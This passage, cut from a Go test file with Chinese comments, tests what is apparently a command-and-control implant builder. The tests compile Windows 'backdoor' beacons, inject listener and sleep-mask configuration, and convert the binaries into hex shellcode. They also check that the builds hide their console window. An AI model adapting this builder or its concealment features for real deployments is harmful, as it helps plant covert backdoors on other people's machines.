				t.Fatalf("windows/%s 产物子系统=%d，期望 GUI=%d", c.arch, sub, peSubsystemWindowsGUI)
			}

			raw, err := os.ReadFile(built.path)
			if err != nil {
				t.Fatalf("读取编译产物失败：%v", err)
			}
			// 编译产物本身必须是目标架构 PE（386 不能误编成 amd64）。
			if got := peMachineOfBytes(t, raw); got != c.machine {
				t.Fatalf("编译产物 Machine=0x%X，期望 0x%X", got, c.machine)
			}

			// 注入的配置里必须带独立 beacon_id：否则注入实例与在跑后门同 id。
			blob, _ := json.Marshal(leaf)
			encodedCfg := base64.StdEncoding.EncodeToString(blob)
			if !strings.Contains(string(raw), encodedCfg) {
				t.Fatal("编译产物里没有注入的配置（beacon_id / listener_addr）")
			}
			// 解回 JSON，确认注入配置与手工 beacon.json 等价：file_node 路由与运行参数
			// 都在（这正是“注入实例插件不可用”的根因修复点）。
			var decodedCfg map[string]any
			if err := json.Unmarshal(mustDecodeBase64(t, encodedCfg), &decodedCfg); err != nil {
				t.Fatalf("注入配置不是合法 JSON：%v", err)
			}
			fn, ok := decodedCfg["file_node"].(map[string]any)
			if !ok {
				t.Fatalf("注入配置里没有 file_node：%v", decodedCfg)
			}
			if fn["plugin_route"] != routeList[routes.IdxPluginPull] ||
				fn["push_route"] != routeList[routes.IdxPush] {
				t.Fatalf("注入配置里的 file_node 路由不对：%v", fn)
			}
			if decodedCfg["jitter_percent"] != float64(builderDefaultJitterPercent) ||
				decodedCfg["sleep_seconds"] != float64(builderDefaultSleepSeconds) ||
				decodedCfg["startup_delay_seconds"] != float64(builderDefaultStartupDelaySeconds) ||
				decodedCfg["sleep_mask_heap"] != builderDefaultSleepMaskHeap {
				t.Fatalf("注入配置缺少运行默认值：%v", decodedCfg)
			}

			sc, err := buildWindowsShellcode(built.path)
			if err != nil {
				t.Fatalf("生成注入载荷失败：%v", err)
			}
			if !strings.HasSuffix(sc.filename, ".hex") {
				t.Fatalf("产物文件名不符：%q", sc.filename)
			}
			if sc.sizeBytes != int64(len(sc.data)) || sc.sizeBytes < 1024 {
				t.Fatalf("产物大小不自洽：sizeBytes=%d len(data)=%d", sc.sizeBytes, len(sc.data))
			}
			sum := sha256.Sum256(sc.data)
			if hex.EncodeToString(sum[:]) != sc.sha256 {
				t.Fatal("产物 sha256 与内容不一致")
			}
			decoded, err := hex.DecodeString(string(sc.data))
			if err != nil || len(decoded) == 0 {
				t.Fatalf("产物不是合法 hex 文本：%v len=%d", err, len(decoded))
			}
			// 注入载荷是整份 PE 映像的 hex 文本：解码后必须是 MZ 开头且架构正确。
			if len(decoded) < 2 || decoded[0] != 'M' || decoded[1] != 'Z' {
				t.Fatal("注入载荷解码后不是 PE 映像（MZ 头缺失）")
			}
			if got := peMachineOfBytes(t, decoded); got != c.machine {
				t.Fatalf("注入载荷解码后 Machine=0x%X，期望 0x%X", got, c.machine)
			}
			if !strings.Contains(string(decoded), encodedCfg) {
				t.Fatal("注入载荷里没有编译期配置")
			}
		})
	}
}

// peMachineOfBytes 读取 PE 映像（文件字节或整份内存映像）COFF 头的 Machine 字段。
// 只解析 MZ + e_lfanew + PE 签名，不依赖节表，因此对 hex 解码后的内存映像同样适用。
func peMachineOfBytes(t *testing.T, raw []byte) uint16 {
	t.Helper()
	if len(raw) < 0x40 || raw[0] != 'M' || raw[1] != 'Z' {
		t.Fatalf("不是 PE 映像（缺 MZ 头，len=%d）", len(raw))
	}
	lfanew := int(binary.LittleEndian.Uint32(raw[0x3c:0x40]))
	if lfanew < 0 || lfanew+6 > len(raw) || string(raw[lfanew:lfanew+4]) != "PE\x00\x00" {
		t.Fatalf("PE 头非法（lfanew=%d，len=%d）", lfanew, len(raw))
	}
	return binary.LittleEndian.Uint16(raw[lfanew+4 : lfanew+6])
}

// TestBuildLDFlagsWindowsGUI 守护：Windows 目标默认使用 GUI 子系统（无控制台
// 黑窗），只有显式勾选 console 调试选项时才保留控制台；Linux 目标不受影响。
func TestBuildLDFlagsWindowsGUI(t *testing.T) {
	cases := []struct {
		name    string
		target  string
		options []string
		wantGUI bool
	}{
		{"windows 默认", "windows", nil, true},
		{"windows trimpath", "windows", []string{compileTrimpath}, true},
		{"windows win7", "windows", []string{compileTrimpath, compileWin7}, true},
		{"windows 控制台调试", "windows", []string{compileConsole}, false},
		{"linux", "linux", nil, false},
	}
	for _, c := range cases {
		flags := buildLDFlags(c.target, c.options)
		if !strings.Contains(flags, "-s -w") {
			t.Fatalf("%s：缺少 -s -w：%q", c.name, flags)
		}
		if got := strings.Contains(flags, "-H=windowsgui"); got != c.wantGUI {
			t.Fatalf("%s：-H=windowsgui 存在性=%v，期望 %v（flags=%q）", c.name, got, c.wantGUI, flags)
		}
	}
}

// TestCompileWindowsSubsystem 守护端到端效果：编译出来的 Windows PE 子系统
// 必须是 GUI(2)——系统不会给进程创建控制台窗口；显式 console 选项时才是
// 控制台(3)。这是“后门不再弹黑窗”的根因验证。
func TestCompileWindowsSubsystem(t *testing.T) {
	if testing.Short() {
		t.Skip("-short 模式跳过真实编译用例")
	}
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t),
		WorkDir:   t.TempDir(),
	}, "00", "127.0.0.1:27001")

	built, err := b.compile(context.Background(), "windows", "amd64", []string{compileTrimpath}, nil)
	if err != nil {
		t.Fatalf("编译 windows 后门失败：%v", err)
	}
	defer os.RemoveAll(built.dir)
	if sub := peSubsystem(t, built.path); sub != peSubsystemWindowsGUI {
		t.Fatalf("默认 windows 产物子系统=%d，期望 GUI=%d（否则会出现黑色控制台窗口）",
			sub, peSubsystemWindowsGUI)
	}

	builtConsole, err := b.compile(context.Background(), "windows", "amd64",
		[]string{compileTrimpath, compileConsole}, nil)
	if err != nil {
		t.Fatalf("编译 windows 控制台调试版失败：%v", err)
	}
	defer os.RemoveAll(builtConsole.dir)
	if sub := peSubsystem(t, builtConsole.path); sub != peSubsystemWindowsCUI {
		t.Fatalf("console 调试版子系统=%d，期望控制台=%d", sub, peSubsystemWindowsCUI)
	}
}

// PE 子系统常量（IMAGE_SUBSYSTEM_*）。
const (
	peSubsystemWindowsGUI = 2
	peSubsystemWindowsCUI = 3
)

// peSubsystem 读取 PE 可选头里的 Subsystem 字段。
func peSubsystem(t *testing.T, path string) uint16 {
	t.Helper()
	f, err := pe.Open(path)
	if err != nil {
		t.Fatalf("打开 PE 失败（%s）：%v", path, err)
	}
	defer f.Close()
	switch oh := f.OptionalHeader.(type) {
	case *pe.OptionalHeader64:
		return oh.Subsystem
	case *pe.OptionalHeader32:
		return oh.Subsystem
	default:
		t.Fatalf("未知的可选头类型：%T", f.OptionalHeader)
		return 0
	}
}

// TestBuilderMenuConsoleOption 守护：console 调试选项出现在 Windows 目标的编译
// 选项里（默认不选），Linux 目标置灰并给出原因。
func TestBuilderMenuConsoleOption(t *testing.T) {
	b := newPayloadBuilder(builderConfig{}, "", "127.0.0.1:27901")
	if ok, _ := b.available(); !ok {
		t.Skip("本机没有可用的 Go 工具链，跳过菜单用例")
	}
	menu, err := b.menu("windows", "amd64")
	if err != nil {
		t.Fatalf("组装 Windows 菜单失败：%v", err)
	}
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("Windows 菜单不合规：%v", err)
	}
	opt := findMenuOption(menu.GetCompileOptions(), compileConsole)
	if opt == nil || !opt.GetEnabled() || opt.GetDefaultSelected() {
		t.Fatalf("Windows 菜单里的 console 选项状态不对：%+v", opt)
	}

	menu, err = b.menu("linux", "amd64")
	if err != nil {
		t.Fatalf("组装 Linux 菜单失败：%v", err)
	}
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("Linux 菜单不合规：%v", err)
	}
	opt = findMenuOption(menu.GetCompileOptions(), compileConsole)
	if opt == nil || opt.GetEnabled() || opt.GetDisabledReason() == "" {
		t.Fatalf("Linux 菜单里的 console 选项应置灰并给出原因：%+v", opt)
	}
}

// findMenuOption 在菜单段里按 value 找选项，找不到返回 nil。
func findMenuOption(section *pb.BuilderSection, value string) *pb.BuilderOption {
	if section == nil {
		return nil
	}
	for _, opt := range section.GetOptions() {
		if opt.GetValue() == value {
			return opt
		}
	}
	return nil
}
